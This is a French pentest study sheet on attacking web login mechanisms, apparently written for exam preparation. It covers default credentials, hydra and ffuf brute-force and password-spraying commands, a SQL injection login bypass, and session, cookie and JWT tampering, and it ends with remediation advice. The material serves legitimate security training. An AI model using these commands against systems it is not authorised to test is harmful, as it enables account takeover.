---
technique: "Attaques d'authentification"
os: Web
categorie: Authentification
tags: [web, authentication, brute-force, hydra, session]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# Attaques d'authentification

Principe : contourner ou forcer un mécanisme de connexion pour obtenir un **compte valide** (souvent admin). Première chose à tester sur tout panel de login.

---

## 1. Credentials par défaut / faibles
Toujours tester avant de brute-forcer :
```
admin:admin   admin:password   admin:admin123
root:root     admin:<nom_appli>   test:test
```
Cherche aussi les **creds par défaut du produit** (Tomcat, phpMyAdmin, routeurs...) sur le net ou dans la doc.

---

## 2. Brute force / password spraying
**Hydra** (formulaire POST) :
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt cible http-post-form \
"/login.php:username=^USER^&password=^PASS^:F=incorrect"
#   F=<texte présent en cas d'échec>   (ou S=<texte de succès>)

# HTTP Basic Auth
hydra -L users.txt -P pass.txt cible http-get /admin/

# SSH (après avoir trouvé un user)
hydra -l user -P rockyou.txt ssh://<IP>
```
**ffuf** (alternative, bon pour repérer le code/longueur de réponse qui change) :
```bash
ffuf -u http://cible/login -X POST -d "user=admin&pass=FUZZ" \
-w rockyou.txt -H "Content-Type: application/x-www-form-urlencoded" -fc 200
```

> Password spraying : **1 mot de passe** sur **beaucoup d'users** (évite le verrouillage de compte).

---

## 3. Bypass logiques
- **SQLi** sur le login → `' OR 1=1 -- -` ([[SQL-Injection]])
- **Réponse de connexion** modifiable (dans Burp, change `success:false` → `true`)
- **Oubli de mot de passe** mal fichu (token prévisible, réponse qui fuit l'info)
- **Énumération d'utilisateurs** : message différent "user inconnu" vs "mauvais mot de passe" → liste de users valides

---

## 4. Attaques de session
- **Cookie prévisible** (`role=user` → `role=admin`, `isAdmin=0` → `1`)
- **JWT** : alg=none, clé faible (crack avec `hashcat -m 16500`), modification du payload
- **Session fixation**, cookie sans flags `HttpOnly`/`Secure` (→ vol via [[XSS]])

---

## Méthode en examen
1. Teste les **creds par défaut** (gratuit, rapide).
2. **Énumère** les users (messages d'erreur, `/register`).
3. **Brute force** ciblé avec hydra (bon critère d'échec F=).
4. Teste les **bypass** (SQLi, manipulation de cookie/réponse).

## Pièges
- Le critère `F=`/`S=` de hydra doit être **exact** (copie le texte réel de la page d'échec).
- Attention au **rate-limiting / lockout** : préfère le spraying au brute force massif.

## Remédiation
- MFA, politique de mot de passe, rate-limiting + lockout, messages d'erreur génériques.
- Cookies signés + `HttpOnly`/`Secure`, JWT avec algo et clé forts.
